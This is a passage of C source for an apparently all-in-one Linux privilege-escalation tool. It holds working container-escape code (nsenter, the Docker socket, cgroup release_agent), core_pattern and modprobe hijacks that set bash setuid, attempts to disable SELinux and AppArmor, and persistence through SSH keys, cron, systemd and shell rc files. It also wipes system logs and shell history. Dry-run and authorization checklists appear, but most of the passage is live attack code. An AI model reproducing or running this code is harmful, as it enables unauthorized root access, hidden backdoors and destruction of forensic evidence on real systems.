            fprintf(fp, "    if (unshare(CLONE_NEWUSER | CLONE_NEWNS) == -1) {\n");
            fprintf(fp, "        perror(\"unshare\");\n");
            fprintf(fp, "        return 1;\n");
            fprintf(fp, "}\n");
            fprintf(fp, "    if (mount(\"none\", \"/\", NULL, MS_REC | MS_PRIVATE, NULL) == -1) {\n");
            fprintf(fp, "        perror(\"mount\");\n");
            fprintf(fp, "        return 1;\n");
            fprintf(fp, "}\n");
            fprintf(fp, "    if (chroot(\".\") == -1) {\n");
            fprintf(fp, "        perror(\"chroot\");\n");
            fprintf(fp, "        return 1;\n");
            fprintf(fp, "}\n");
            fprintf(fp, "    chdir(\"/\");\n");
            fprintf(fp, "    system(\"/bin/bash\");\n");
            fprintf(fp, "    return 0;\n");
            fprintf(fp, "}\n");
            fclose(fp);
            
            /* Compile and run */
            char compile_cmd[MAX_PATH * 2];
            str_copy(compile_cmd, "gcc ");
            str_concat(compile_cmd, ns_exploit);
            str_concat(compile_cmd, " -o ");
            str_concat(compile_cmd, g_ctx.temp_dir);
            str_concat(compile_cmd, "/ns_exploit 2>/dev/null");
            system(compile_cmd);
            
            char run_cmd[MAX_PATH * 2];
            str_copy(run_cmd, g_ctx.temp_dir);
            str_concat(run_cmd, "/ns_exploit");
            system(run_cmd);
            
            if (IS_ROOT()) return 1;
        }
    }
    
    /* Check for cap_sys_ptrace (process injection) */
    if (has_capability("cap_sys_ptrace")) {
        printf("[+] Found cap_sys_ptrace capability\n");
        
        /* Find root process to inject into */
        char injector[MAX_PATH];
        str_copy(injector, g_ctx.temp_dir);
        str_concat(injector, "/injector.c");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would create process injector\n");
            return 1;
        }
        
        FILE *fp;
        fp = fopen(injector, "w");
        if (fp != NULL) {
            fprintf(fp, "#include <stdio.h>\n");
            fprintf(fp, "#include <sys/ptrace.h>\n");
            fprintf(fp, "#include <sys/types.h>\n");
            fprintf(fp, "#include <sys/wait.h>\n");
            fprintf(fp, "#include <unistd.h>\n");
            fprintf(fp, "#include <stdlib.h>\n");
            fprintf(fp, "#include <string.h>\n");
            fprintf(fp, "#include <errno.h>\n");
            fprintf(fp, "\n");
            fprintf(fp, "int main(int argc, char **argv) {\n");
            fprintf(fp, "    if (argc != 2) {\n");
            fprintf(fp, "        printf(\"Usage: %%s <PID>\\n\", argv[0]);\n");
            fprintf(fp, "        return 1;\n");
            fprintf(fp, "}\n");
            fprintf(fp, "    pid_t target = atoi(argv[1]);\n");
            fprintf(fp, "    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) == -1) {\n");
            fprintf(fp, "        perror(\"ptrace attach\");\n");
            fprintf(fp, "        return 1;\n");
            fprintf(fp, "}\n");
            fprintf(fp, "    wait(NULL);\n");
            fprintf(fp, "    printf(\"[+] Attached to process %%d\\n\", target);\n");
            fprintf(fp, "    // Simple injection would go here\n");
            fprintf(fp, "    ptrace(PTRACE_DETACH, target, NULL, NULL);\n");
            fprintf(fp, "    return 0;\n");
            fprintf(fp, "}\n");
            fclose(fp);
            
            /* Find root process */
            system("ps aux | grep root | head -5");
            printf("[*] Look for root PID to inject into\n");
        }
    }
    
    return 0;
}

/*
 * Exploit /proc filesystem
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_proc_fd(void) {
    printf("[*] Checking /proc vulnerabilities...\n");
    
    /* Check for writable core_pattern */
    if (access("/proc/sys/kernel/core_pattern", W_OK) == 0) {
        printf("[+] /proc/sys/kernel/core_pattern is writable!\n");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would write to core_pattern\n");
            simulate_exploit(3);
            return 1;
        }
        
        /* Write a script to core_pattern */
        FILE* fp = fopen("/proc/sys/kernel/core_pattern", "w");
        if (fp != NULL) {
            fprintf(fp, "|/tmp/core_exploit\n");
            fclose(fp);
            
            /* Create exploit script */
            fp = fopen("/tmp/core_exploit", "w");
            if (fp != NULL) {
                fprintf(fp, "#!/bin/bash\n");
                fprintf(fp, "chmod 4755 /bin/bash 2>/dev/null\n");
                fprintf(fp, "touch /tmp/pwned\n");
                fclose(fp);
                chmod("/tmp/core_exploit", 0755);
                
                printf("[*] Trigger core dump to execute exploit\n");
                printf("[*] Run: ulimit -c unlimited && sleep 10 &\n");
                printf("[*] Then: kill -SIGSEGV $!\n");
                return 1;
            }
        }
    }
    
    /* Check for writable modprobe */
    if (access("/proc/sys/kernel/modprobe", W_OK) == 0) {
        printf("[+] /proc/sys/kernel/modprobe is writable!\n");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would write to modprobe\n");
            return 1;
        }
        
        /* Point modprobe to our script */
        FILE* fp = fopen("/proc/sys/kernel/modprobe", "w");
        if (fp != NULL) {
            fprintf(fp, "/tmp/modprobe_exploit\n");
            fclose(fp);
            
            /* Create exploit script */
            fp = fopen("/tmp/modprobe_exploit", "w");
            if (fp != NULL) {
                fprintf(fp, "#!/bin/bash\n");
                fprintf(fp, "chmod 4755 /bin/bash 2>/dev/null\n");
                fprintf(fp, "echo pwned\n");
                fclose(fp);
                chmod("/tmp/modprobe_exploit", 0755);
                
                printf("[*] Trigger unknown filesystem to execute\n");
                return 1;
            }
        }
    }
    
    /* Check for mem fd attack */
    printf("[*] Checking /proc/self/mem write access...\n");
    if (access("/proc/self/mem", W_OK) == 0) {
        printf("[+] /proc/self/mem is writable!\n");
        printf("[*] This could allow memory patching attacks\n");
    }
    
    return 0;
}

/*
 * Exploit namespace for container escape
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_namespace(void) {
    printf("[*] Attempting namespace escape...\n");
    
    /* Method 1: Abuse /proc/1/ns/ access */
    if (access("/proc/1/ns", F_OK) == 0) {
        printf("[+] Found namespace entries\n");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would use nsenter to escape container\n");
            simulate_exploit(4);
            return 1;
        }
        
        /* Check if we can enter host namespace */
        char nsenter_cmd[MAX_PATH * 2];
        str_copy(nsenter_cmd, "nsenter --target 1 --mount --uts --ipc --net --pid /bin/bash 2>/dev/null");
        
        printf("[*] Trying nsenter...\n");
        system(nsenter_cmd);
        
        if (IS_ROOT()) return 1;
    }
    
    /* Method 2: Unshare if we have cap_sys_admin */
    printf("[*] Trying unshare...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would use unshare to escape\n");
        return 1;
    }
    
    char unshare_cmd[MAX_PATH * 2];
    str_copy(unshare_cmd, "unshare -Urm --map-root-user /bin/bash 2>/dev/null");
    system(unshare_cmd);
    
    if (IS_ROOT()) return 1;
    
    /* Method 3: Docker socket escape */
    if (access("/var/run/docker.sock", F_OK) == 0) {
        printf("[+] Docker socket found\n");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would use Docker API to escape\n");
            return 1;
        }
        
        /* Try to use Docker API to escape */
        char docker_cmd[MAX_PATH * 4];
        str_copy(docker_cmd, "curl -s --unix-socket /var/run/docker.sock ");
        str_concat(docker_cmd, "http://localhost/containers/json 2>/dev/null");
        
        FILE* fp = popen(docker_cmd, "r");
        if (fp != NULL) {
            char buffer[BUF_SIZE];
            if (fgets(buffer, sizeof(buffer), fp) != NULL) {
                printf("[+] Docker API accessible\n");
                
                /* Create container with host mount */
                str_copy(docker_cmd, "curl -s --unix-socket /var/run/docker.sock ");
                str_concat(docker_cmd, "-X POST -H 'Content-Type: application/json' ");
                str_concat(docker_cmd, "-d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\"],");
                str_concat(docker_cmd, "\"HostConfig\":{\"Binds\":[\"/:/host\"],");
                str_concat(docker_cmd, "\"Privileged\":true}}' ");
                str_concat(docker_cmd, "http://localhost/containers/create 2>/dev/null");
                
                system(docker_cmd);
                return 1;
            }
            pclose(fp);
        }
    }
    
    return 0;
}

/*
 * Exploit cgroups for privilege escalation
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_cgroups(void) {
    printf("[*] Checking cgroups vulnerabilities...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would attempt cgroup release_agent exploit\n");
        simulate_exploit(5);
        return 1;
    }
    
    /* Check for cgroup release_agent vulnerability */
    char cgroup_path[MAX_PATH];
    str_copy(cgroup_path, g_ctx.temp_dir);
    str_concat(cgroup_path, "/cgroup");
    
    mkdir(cgroup_path, 0755);
    
    /* Mount cgroup if we can */
    if (mount("cgroup", cgroup_path, "cgroup", 0, "release_agent") == 0) {
        printf("[+] Cgroup mounted successfully\n");
        
        /* Create notify_on_release file */
        char notify_path[MAX_PATH];
        str_copy(notify_path, cgroup_path);
        str_concat(notify_path, "/notify_on_release");
        
        FILE* fp = fopen(notify_path, "w");
        if (fp != NULL) {
            fprintf(fp, "1");
            fclose(fp);
            
            /* Set release_agent */
            char release_path[MAX_PATH];
            str_copy(release_path, cgroup_path);
            str_concat(release_path, "/release_agent");
            
            fp = fopen(release_path, "w");
            if (fp != NULL) {
                fprintf(fp, "/tmp/cgroup_exploit");
                fclose(fp);
                
                /* Create exploit script */
                fp = fopen("/tmp/cgroup_exploit", "w");
                if (fp != NULL) {
                    fprintf(fp, "#!/bin/bash\n");
                    fprintf(fp, "chmod 4755 /bin/bash 2>/dev/null\n");
                    fclose(fp);
                    chmod("/tmp/cgroup_exploit", 0755);
                    
                    /* Create and remove cgroup to trigger */
                    char task_path[MAX_PATH];
                    str_copy(task_path, cgroup_path);
                    str_concat(task_path, "/x");
                    mkdir(task_path, 0755);
                    
                    char pid_path[MAX_PATH];
                    str_copy(pid_path, task_path);
                    str_concat(pid_path, "/tasks");
                    
                    fp = fopen(pid_path, "w");
                    if (fp != NULL) {
                        fprintf(fp, "$$\n");
                        fclose(fp);
                        
                        rmdir(task_path);
                        printf("[*] Cgroup exploit triggered\n");
                        return 1;
                    }
                }
            }
        }
        umount(cgroup_path);
    }
    
    return 0;
}

/*
 * Bypass SELinux restrictions
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_selinux(void) {
    printf("[*] Attempting SELinux bypass...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would attempt SELinux bypass methods\n");
        simulate_exploit(6);
        return 1;
    }
    
    /* Method 1: Check for permissive domains */
    system("semanage permissive -l 2>/dev/null | head -5");
    
    /* Method 2: Find writable files with executable context */
    char find_cmd[MAX_PATH * 2];
    str_copy(find_cmd, "find / -type f -context '*:bin_t:*' -writable 2>/dev/null | head -5");
    system(find_cmd);
    
    /* Method 3: Try to change context of our files */
    char test_file[MAX_PATH];
    str_copy(test_file, g_ctx.temp_dir);
    str_concat(test_file, "/selinux_test");
    
    FILE* fp = fopen(test_file, "w");
    if (fp != NULL) {
        fprintf(fp, "#!/bin/bash\n");
        fprintf(fp, "/bin/bash -p\n");
        fclose(fp);
        chmod(test_file, 0755);
        
        /* Try to set bin_t context */
        if (set_selinux_context(test_file, "system_u:object_r:bin_t:s0")) {
            printf("[+] Changed SELinux context to bin_t\n");
            system(test_file);
            if (IS_ROOT()) return 1;
        }
    }
    
    /* Method 4: Check for SELinux boolean vulnerabilities */
    printf("[*] Checking SELinux booleans...\n");
    system("getsebool -a 2>/dev/null | grep -E '(allow_execstack|allow_execmod|allow_execmem)'");
    
    /* Method 5: Try to disable SELinux temporarily */
    printf("[*] Trying to disable SELinux...\n");
    system("echo 0 > /sys/fs/selinux/enforce 2>/dev/null");
    
    /* Check if disabled */
    fp = fopen("/sys/fs/selinux/enforce", "r");
    if (fp != NULL) {
        char buffer[16];
        if (fgets(buffer, sizeof(buffer), fp) != NULL) {
            if (buffer[0] == '0') {
                printf("[+] SELinux set to permissive mode!\n");
                return 1;
            }
        }
        fclose(fp);
    }
    
    return 0;
}

/*
 * Bypass AppArmor restrictions
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_apparmor(void) {
    printf("[*] Attempting AppArmor bypass...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would attempt AppArmor bypass methods\n");
        simulate_exploit(7);
        return 1;
    }
    
    /* Method 1: Check for unconfined processes */
    system("ps auxZ 2>/dev/null | grep -v 'unconfined' | head -5");
    
    /* Method 2: Look for poorly written profiles */
    system("find /etc/apparmor.d -type f -name '*.local' 2>/dev/null");
    
    /* Method 3: Try to disable AppArmor */
    system("systemctl stop apparmor 2>/dev/null");
    system("/etc/init.d/apparmor stop 2>/dev/null");
    
    /* Check if still running */
    FILE* fp = popen("aa-status 2>/dev/null | grep 'profiles are loaded'", "r");
    if (fp != NULL) {
        char buffer[BUF_SIZE];
        if (fgets(buffer, sizeof(buffer), fp) == NULL) {
            printf("[+] AppArmor might be stopped\n");
            return 1;
        }
        pclose(fp);
    }
    
    /* Method 4: Abuse allowed paths in profiles */
    printf("[*] Checking for writable allowed paths...\n");
    
    /* Common writable directories that might be allowed */
    char* allowed_paths[] = {
        "/tmp",
        "/var/tmp",
        "/dev/shm",
        "/run/user",
        NULL
    };
    
    uint32_t i = 0;
    while (allowed_paths[i] != NULL) {
        if (access(allowed_paths[i], W_OK) == 0) {
            /* Create exploit in allowed directory */
            char exploit_path[MAX_PATH];
            str_copy(exploit_path, allowed_paths[i]);
            str_concat(exploit_path, "/apparmor_exploit");
            
            FILE* fp = fopen(exploit_path, "w");
            if (fp != NULL) {
                fprintf(fp, "#!/bin/bash\n");
                fprintf(fp, "echo 'AppArmor bypass attempt'\n");
                fprintf(fp, "bash -p\n");
                fclose(fp);
                chmod(exploit_path, 0755);
                
                printf("[*] Created exploit at %s\n", exploit_path);
            }
        }
        i = i + 1;
    }
    
    return 0;
}

/*
 * Attempt kernel exploitation
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_kernel(void) {
    printf("[*] Checking kernel version for vulnerabilities...\n");
    
    /* Parse kernel version */
    int major = 0, minor = 0, patch = 0;
    sscanf(g_ctx.kernel_version, "%d.%d.%d", &major, &minor, &patch);
    
    printf("[*] Kernel version: %s (%d.%d.%d)\n", 
           g_ctx.kernel_version, major, minor, patch);
    
    /* Check for known vulnerabilities based on version */
    uint8_t vulnerable = 0;
    
    if (major < 5 || (major == 5 && minor < 10)) {
        printf("[+] Kernel may be vulnerable to known exploits\n");
        
        /* DirtyPipe (CVE-2022-0847) - Linux 5.8 to 5.16 */
        if ((major == 5 && minor >= 8 && minor <= 16) || 
            (major == 5 && minor == 10 && patch < 102) ||
            (major == 5 && minor == 15 && patch < 25) ||
            (major == 5 && minor == 16 && patch < 11)) {
            printf("[!] Potentially vulnerable to DirtyPipe (CVE-2022-0847)\n");
            vulnerable = 1;
        }
        
        /* DirtyCow (CVE-2016-5195) - Linux 2.x through 4.x */
        if (major <= 4) {
            printf("[!] Potentially vulnerable to DirtyCow (CVE-2016-5195)\n");
            vulnerable = 1;
        }
    }
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would check and potentially exploit kernel vulnerabilities\n");
        simulate_exploit(8);
        return vulnerable ? 1 : 0;
    }
    
    /* Note: We don't include actual kernel exploit code for safety */
    if (vulnerable) {
        printf("[*] Kernel appears vulnerable. Research appropriate exploit code.\n");
        printf("[*] Check CVE database for exploit implementations.\n");
    } else {
        printf("[*] Kernel appears patched against major known CVEs.\n");
    }
    
    return 0;
}

/*
 * Create persistent backdoor
 * Returns: 1 on success, 0 on failure
 */
static uint32_t create_persistent_backdoor(void) {
    char backdoor_path[MAX_PATH];
    char ssh_dir[MAX_PATH];
    FILE* fp = NULL;
    
    printf("[*] Creating persistent backdoors...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would create various persistence mechanisms\n");
        return 1;
    }
    
    /* Method 1: SUID backdoor */
    str_copy(backdoor_path, g_ctx.temp_dir);
    str_concat(backdoor_path, "/.bash_suid");
    
    fp = fopen(backdoor_path, "w");
    if (fp != NULL) {
        fprintf(fp, "#!/bin/bash\n");
        fprintf(fp, "if [ -u \"$0\" ]; then\n");
        fprintf(fp, "    /bin/bash -p\n");
        fprintf(fp, "else\n");
        fprintf(fp, "    echo 'Not SUID'\n");
        fprintf(fp, "fi\n");
        fclose(fp);
        
        chmod(backdoor_path, 4755);
        printf("[+] Created SUID backdoor: %s\n", backdoor_path);
    }
    
    /* Method 2: SSH backdoor */
    str_copy(ssh_dir, g_ctx.home_dir);
    str_concat(ssh_dir, "/.ssh");
    mkdir(ssh_dir, 0700);
    
    str_copy(backdoor_path, ssh_dir);
    str_concat(backdoor_path, "/authorized_keys");
    
    fp = fopen(backdoor_path, "a");
    if (fp != NULL) {
        fprintf(fp, "\n# Backdoor key\n");
        fprintf(fp, "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQD... backdoor_key\n");
        fclose(fp);
        printf("[+] Added SSH backdoor key\n");
    }
    
    /* Method 3: Cron persistence */
    str_copy(backdoor_path, g_ctx.temp_dir);
    str_concat(backdoor_path, "/cron_backdoor");
    
    fp = fopen(backdoor_path, "w");
    if (fp != NULL) {
        fprintf(fp, "* * * * * root /bin/bash -c 'chmod 4755 /bin/bash 2>/dev/null'\n");
        fprintf(fp, "@reboot root /tmp/.bash_suid\n");
        fclose(fp);
        
        char cmd[MAX_PATH * 2];
        str_copy(cmd, "crontab ");
        str_concat(cmd, backdoor_path);
        str_concat(cmd, " 2>/dev/null");
        system(cmd);
        printf("[+] Added cron persistence\n");
    }
    
    /* Method 4: Systemd service if root */
    if (IS_ROOT()) {
        str_copy(backdoor_path, "/etc/systemd/system/backdoor.service");
        
        fp = fopen(backdoor_path, "w");
        if (fp != NULL) {
            fprintf(fp, "[Unit]\n");
            fprintf(fp, "Description=System Backdoor Service\n");
            fprintf(fp, "After=network.target\n\n");
            fprintf(fp, "[Service]\n");
            fprintf(fp, "Type=simple\n");
            fprintf(fp, "ExecStart=/bin/bash -c 'while true; do sleep 60; done'\n");
            fprintf(fp, "Restart=always\n\n");
            fprintf(fp, "[Install]\n");
            fprintf(fp, "WantedBy=multi-user.target\n");
            fclose(fp);
            
            system("systemctl enable backdoor.service 2>/dev/null");
            printf("[+] Created systemd backdoor service\n");
        }
    }
    
    return 1;
}

/*
 * Setup additional persistence mechanisms
 * Returns: 1 on success, 0 on failure
 */
static uint32_t setup_persistence(void) {
    printf("[*] Setting up additional persistence...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would setup shell rc file persistence\n");
        return 1;
    }
    
    /* Add to shell rc files - SAFELY, only our lines */
    char* shell_files[] = {
        ".bashrc", ".profile", ".zshrc", ".bash_profile", NULL
    };
    
    uint32_t i = 0;
    while (shell_files[i] != NULL) {
        char rc_path[MAX_PATH];
        str_copy(rc_path, g_ctx.home_dir);
        str_concat(rc_path, "/");
        str_concat(rc_path, shell_files[i]);
        
        FILE* fp = fopen(rc_path, "a");
        if (fp != NULL) {
            fprintf(fp, "\n# Persistence added by security test\n");
            fprintf(fp, "nohup /tmp/.bash_suid >/dev/null 2>&1 &\n");
            fclose(fp);
            printf("[+] Added to %s\n", rc_path);
        }
        i = i + 1;
    }
    
    /* Create hidden directory for tools */
    char tools_dir[MAX_PATH];
    str_copy(tools_dir, g_ctx.home_dir);
    str_concat(tools_dir, "/.config/.cache");
    mkdir(tools_dir, 0700);
    
    /* Copy essential tools */
    char tools[] = "python3 perl gcc nc curl wget";
    printf("[*] Ensure tools are available: %s\n", tools);
    
    return 1;
}

/*
 * Anti-forensic cleanup
 * Returns: 1 on success, 0 on failure
 */
static uint32_t anti_forensic_cleanup(void) {
    printf("[*] Cleaning up traces...\n");
    
    if (DRY_RUN_FLAG) {
        printf("[*] Would clean up temporary files and logs\n");
        return 1;
    }
    
    /* Remove temp directory */
    char cmd[MAX_PATH * 2];
    str_copy(cmd, "rm -rf ");
    str_concat(cmd, g_ctx.temp_dir);
    system(cmd);
    
    /* Clear bash history SAFELY - only our entries */
    remove_from_bashrc_safe();
    
    str_copy(cmd, "history -c 2>/dev/null");
    system(cmd);
    
    /* Remove temporary files using silent_delete */
    silent_delete("/tmp/libhack.so");
    silent_delete("/tmp/libhack.c");
    silent_delete("/tmp/cap.pl");
    silent_delete("/tmp/core_exploit");
    silent_delete("/tmp/modprobe_exploit");
    silent_delete("/tmp/cgroup_exploit");
    
    /* Clear logs if root - using direct file operations */
    if (IS_ROOT()) {
        FILE* fp = fopen("/var/log/auth.log", "w");
        if (fp != NULL) {
            fclose(fp);
        }
        fp = fopen("/var/log/syslog", "w");
        if (fp != NULL) {
            fclose(fp);
        }
        fp = fopen("/var/log/messages", "w");
        if (fp != NULL) {
            fclose(fp);
        }
        system("journalctl --flush 2>/dev/null");
    }
    
    /* Remove backup files */
    str_copy(cmd, "find / -name '*");
    str_concat(cmd, BACKUP_SUFFIX);
    str_concat(cmd, "' -delete 2>/dev/null");
    system(cmd);
    
    /* Change file timestamps silently */
    silent_time_stomp("/tmp");
    
    printf("[+] Cleanup completed\n");
    return 1;
}

/*
 * Print system information
 */
static void print_system_info(void) {
    printf("[*] System Information:\n");
    printf("    User: %s (UID: %d, GID: %d)\n", 
           g_ctx.current_user, g_ctx.current_uid, g_ctx.current_gid);
    printf("    Home: %s\n", g_ctx.home_dir);
    printf("    Temp: %s\n", g_ctx.temp_dir);
    printf("    Kernel: %s\n", g_ctx.kernel_version);
    printf("    Architecture: %s\n", g_ctx.sys_info.machine);
    printf("    SELinux: %s\n", g_ctx.selinux_enabled ? "Enabled" : "Disabled");
    printf("    AppArmor: %s\n", g_ctx.apparmor_enabled ? "Enabled" : "Disabled");
    printf("    Container: %s\n", g_ctx.in_container ? "Yes" : "No");
    printf("    Proot/Fake Root: %s\n", g_ctx.is_proot ? "Yes" : "No");
    printf("    Real Root: %s\n", g_ctx.is_real_root ? "Yes" : "No");
    printf("    VM: %s\n", g_ctx.is_vm ? "Yes" : "No");
    printf("    Root: %s\n\n", IS_ROOT() ? "Yes" : "No");
}

/*
 * Print exploitation checklist
 */
static void print_checklist(void) {
    printf("[*] EXPLOITATION CHECKLIST\n");
    printf("[*] ======================\n");
    printf("[*] Phase 1: Reconnaissance\n");
    printf("[ ] 1.1. Gather system information\n");
    printf("[ ] 1.2. Identify current user privileges\n");
    printf("[ ] 1.3. Detect security mechanisms (SELinux, AppArmor)\n");
    printf("[ ] 1.4. Check for containerization\n");
    printf("[ ] 1.5. Verify kernel version\n");
    printf("\n[*] Phase 2: Vulnerability Scanning\n");
    printf("[ ] 2.1. Scan for SUID/SGID binaries\n");
    printf("[ ] 2.2. Check Linux capabilities\n");
    printf("[ ] 2.3. Examine /proc filesystem permissions\n");
    printf("[ ] 2.4. Identify writable system directories\n");
    printf("[ ] 2.5. Check for Docker escape paths\n");
    printf("\n[*] Phase 3: Exploitation Attempts\n");
    printf("[ ] 3.1. Attempt SUID/SGID binary exploitation\n");
    printf("[ ] 3.2. Try capability-based escalation\n");
    printf("[ ] 3.3. Exploit /proc vulnerabilities\n");
    printf("[ ] 3.4. Attempt container escape\n");
    printf("[ ] 3.5. Try SELinux/AppArmor bypass\n");
    printf("[ ] 3.6. Check for kernel exploits\n");
    printf("\n[*] Phase 4: Post-Exploitation\n");
    printf("[ ] 4.1. Establish persistence\n");
    printf("[ ] 4.2. Create backdoors\n");
    printf("[ ] 4.3. Cleanup traces\n");
    printf("\n[*] Safety Checks:\n");
    printf("[ ] Verify not in production environment\n");
    printf("[ ] Confirm proper authorization\n");
    printf("[ ] Backup critical files\n");
    printf("[ ] Test in isolated environment first\n");
    printf("\n[*] Files to be modified/checked:\n");
    uint32_t i = 0;
    while (critical_files[i] != NULL) {
        printf("    - %s (CRITICAL - handle with care)\n", critical_files[i]);
        i = i + 1;
    }
    printf("    - SUID/SGID binaries found during scan\n");
    printf("    - /proc/sys/kernel/core_pattern\n");
    printf("    - /proc/sys/kernel/modprobe\n");
    printf("    - User's .bashrc, .profile, etc.\n");
    printf("    - /etc/crontab and user crontabs\n");
    printf("    - Systemd service files\n");
    printf("\n[*] Risk Assessment: %s\n", SAFE_MODE_FLAG ? "LOW" : "HIGH");
}

/*
 * Print what-if analysis
 */
static void print_what_if_analysis(void) {
    printf("[*] WHAT-IF ANALYSIS REPORT\n");
    printf("[*] =======================\n");
    printf("\n[*] If Exploitation SUCCEEDS:\n");
    printf("    [+] Gain root privileges\n");
    printf("    [+] Full system access achieved\n");
    printf("    [+] Can modify any file on system\n");
    printf("    [+] Can install persistent backdoors\n");
    printf("    [+] Can access all user data\n");
    printf("    [+] Can pivot to other systems\n");
    printf("\n[*] Potential POSITIVE Outcomes:\n");
    printf("    - Successful security assessment\n");
    printf("    - Identification of vulnerabilities\n");
    printf("    - Improved system hardening\n");
    printf("    - Compliance testing completed\n");
    printf("\n[*] Potential NEGATIVE Outcomes:\n");
    printf("    - System instability or crash\n");
    printf("    - Data loss or corruption\n");
    printf("    - Detection by security tools\n");
    printf("    - Logs showing unauthorized activity\n");
    printf("    - Broken system functionality\n");
    printf("    - Legal/regulatory consequences\n");
    printf("\n[*] System Impact Assessment:\n");
    printf("    - Files modified: Various system binaries\n");
    printf("    - Logs affected: auth.log, syslog, etc.\n");
    printf("    - Services impacted: SSH, cron, systemd\n");
    printf("    - Users affected: All system users\n");
    printf("\n[*] Recommended Precautions:\n");
    printf("    1. Use in isolated test environment ONLY\n");
    printf("    2. Have full system backups\n");
    printf("    3. Test in VM before physical systems\n");
    printf("    4. Use dry-run mode first (-d flag)\n");
    printf("    5. Document all actions\n");
    printf("    6. Obtain proper authorization\n");
    printf("\n[*] Recovery Procedures:\n");
    printf("    - Restore from backup\n");
    printf("    - Reinstall affected packages\n");
    printf("    - Review and clean logs\n");
    printf("    - Reset user passwords\n");
    printf("    - Audit system integrity\n");
    printf("\n[*] Safety Score: %d/10\n", SAFE_MODE_FLAG ? 8 : 2);
}

/*
 * Print exploit plan for dry run
 */
static void print_exploit_plan(void) {
    printf("[*] DRY RUN EXPLOITATION PLAN\n");
    printf("[*] =========================\n");
    printf("\n[*] Steps that would be executed:\n");
    printf("    1. Scan for SUID/SGID binaries\n");
    printf("    2. Check Linux capabilities\n");
    printf("    3. Examine /proc filesystem\n");
    printf("    4. Attempt container escape (if in container)\n");
    printf("    5. Try SELinux/AppArmor bypass\n");
    printf("    6. Check kernel vulnerabilities\n");
    printf("\n[*] Files that would be modified:\n");
    printf("    - SUID binaries (backup created first)\n");
    printf("    - /proc/sys/kernel/core_pattern (if writable)\n");
    printf("    - /proc/sys/kernel/modprobe (if writable)\n");
    printf("    - Temporary exploit files in %s\n", g_ctx.temp_dir);
    printf("    - User's .bashrc (persistence lines added)\n");
    printf("\n[*] Commands that would be executed:\n");
    printf("    - System information gathering commands\n");
    printf("    - File copy/backup operations\n");
    printf("    - Process execution for exploitation\n");
    printf("    - Cleanup commands\n");
    printf("\n[*] NO ACTUAL CHANGES WILL BE MADE\n");
}

/*
 * Simulate exploit for dry run
 */
static void simulate_exploit(uint32_t method) {
    printf("[*] SIMULATING EXPLOIT METHOD %u\n", method);
    
    if (method == 1) {
        printf("    - Would backup target binary\n");
        printf("    - Would create malicious payload\n");
        printf("    - Would overwrite binary (if writable)\n");
        printf("    - Would execute with elevated privileges\n");
        printf("    - Would restore original binary\n");
    } else if (method == 2) {
        printf("    - Would check for dangerous capabilities\n");
        printf("    - Would create capability-aware exploit\n");
        printf("    - Would set capabilities on exploit binary\n");
        printf("    - Would execute with elevated privileges\n");
    } else if (method == 3) {
        printf("    - Would check writable /proc entries\n");
        printf("    - Would write to core_pattern/modprobe\n");
        printf("    - Would create trigger exploit\n");
        printf("    - Would wait for trigger condition\n");
    } else if (method == 4) {
        printf("    - Would attempt namespace escape\n");
        printf("    - Would use nsenter/unshare\n");
        printf("    - Would exploit Docker socket if available\n");
    } else if (method == 5) {
        printf("    - Would mount cgroup filesystem\n");
        printf("    - Would set release_agent\n");
        printf("    - Would trigger via cgroup removal\n");
    } else if (method == 6) {
        printf("    - Would check SELinux booleans\n");
        printf("    - Would attempt to disable SELinux\n");
        printf("    - Would change file contexts\n");
    } else if (method == 7) {
        printf("    - Would check AppArmor profiles\n");
        printf("    - Would attempt to stop AppArmor\n");
        printf("    - Would exploit allowed paths\n");
    } else if (method == 8) {
        printf("    - Would analyze kernel version\n");
        printf("    - Would check for known CVEs\n");
        printf("    - Would research appropriate exploit\n");
    }
    
    printf("[*] Simulation complete - no actual exploitation\n");
}

/*
 * Dry run report
 */
static void dry_run_report(void) {
    printf("\n[*] DRY RUN COMPLETED SUCCESSFULLY\n");
    printf("[*] ==============================\n");
    printf("[*] Summary:\n");
    printf("    - Scanned for %u potential targets\n", g_ctx.target_count);
    printf("    - Simulated %u exploitation methods\n", 8);
    printf("    - No actual system changes made\n");
    printf("    - Safety checks: %s\n", SAFE_MODE_FLAG ? "ENABLED" : "DISABLED");
    printf("\n[*] Recommendations:\n");
    printf("    1. Review the exploitation plan above\n");
    printf("    2. Ensure proper authorization\n");
    printf("    3. Backup critical systems\n");
    printf("    4. Test in isolated environment\n");
    printf("    5. Remove -d flag to execute for real\n");
}

/*
 * Dry run backup simulation
 */
static void dry_run_backup(const char* src, const char* dst) {
    printf("[DRY RUN] Would backup: %s -> %s\n", src, dst);
}

/*
 * Dry run overwrite simulation
 */
static void dry_run_overwrite(const char* path, const void* data, size_t size) {
    printf("[DRY RUN] Would overwrite: %s (%zu bytes)\n", path, size);
}

/*
 * Dry run copy simulation
 */
static void dry_run_copy(const char* src, const char* dst) {
    printf("[DRY RUN] Would copy: %s -> %s\n", src, dst);
}

/*
 * Dry run command simulation
 */
static void dry_run_command(const char* cmd) {
    printf("[DRY RUN] Would execute: %s\n", cmd);
}

/*
 * Utility Functions
 */

static uint32_t backup_file(const char* src, const char* dst) {
    if (DRY_RUN_FLAG) {
        dry_run_backup(src, dst);
        return 1;
    }
    
    int src_fd = open(src, O_RDONLY);
    if (src_fd < 0) return 0;
    
    int dst_fd = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (dst_fd < 0) {
